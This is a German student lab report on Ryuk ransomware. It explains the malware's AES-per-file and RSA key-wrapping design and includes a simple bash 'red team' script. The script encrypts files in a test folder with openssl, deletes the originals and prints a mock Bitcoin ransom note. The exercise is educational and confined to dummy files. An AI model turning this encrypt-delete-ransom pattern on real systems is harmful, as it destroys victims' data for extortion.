------
# Ryuk Ransomware
## Arbeitsbericht ITSE-Labor
## 4AHITS Robin Dicker 05.10.2026

------

 <br>
 
# Übung Ryuk Ransomware

<br>
 
### Angreifer Ablauf
 
- Warum AES-256-CBC für das verschlüsseln der einzelnen Dateien
  
    symmetrischer Algorithmus -> schnelle und effiziente verschlüsselung
- Warum AES-Key für jede Datei

    Wenn jede Datei einen eigenen Schlüssel hat ist es nicht so schlimm wenn 1 Schlüssel komplimiert wird
- Warum AES key mit RSA verschlüsseln
  
    AES übernimmt die großen Daten -> RSA nur den AES Key damit es sicher und schnell ist
- Warum an die Datei angehängt
  
    Damit man weiß welche Datei zu welchem Key gehört
- Warum wird er victim rsa priv key mit AES verschlüsselt
  
    Damit jemand lokal auf dem PC den Schlüssel nicht einfach finden kann
- Warum wird ein globaler RSA Key verwendet um aes_victim_key zu verschlüsseln
  
    Dass der gleiche Schlüssel für mehrere Opfer benutzt werden kann

------

<br>

### Skizze

![SkizzeRyuk](Image.jfif)

------

<br>

### Ryuk - Red Team

Skript:
```bash
#!/usr/bin/env bash
DIR="./testdata"
DATEI="$DIR/ryuk.txt"

mkdir -p "$DIR"
touch "$DIR/datei1.txt" "$DIR/datei2.txt" "$DIR/datei3.txt"

echo "Ryuk Encryption oder so" > "$DATEI"

for file in "$DIR"/*; do
    if [[ -f "$file" ]]; then
    openssl enc -aes-256-cbc -salt -pbkdf2 \
    -in "$file" \
    -out "$file.enc"
    rm $file
    fi
done

echo
echo "========================================"
echo "              RYUK"
echo "========================================"
echo "Ihre Dateine sind komprimiert"
echo "Überweisen Sie x€ an Bitcoin addresse x"
echo "Sonst rechnen Sie mit veröffentlichung der Datein"
echo "========================================"
```

<br>

Anwendung:
```bash
nano ryuk_test
chmod +x ryuk_test
./ryuk_test
ls -l ./testdata
```
<br>
Nicht weiter gekommen weil ich an einem der Montage wo wir ITSE hatten gefehlt habe.
<br>

-----

<br>

### Quellen

 <br>

[Checkpoint Research – Ryuk-Ransomware Campaign](https://research.checkpoint.com/2018/ryuk-ransomware-targeted-campaign-break/)  <br>
[CrowdStrike – Ryuk: Big Game Hunting](https://www.crowdstrike.com/en-us/blog/big-game-hunting-with-ryuk-another-lucrative-targeted-ransomware/)  <br>
Und etwas KI beim Recherchieren zu Befehlen & der Skizze






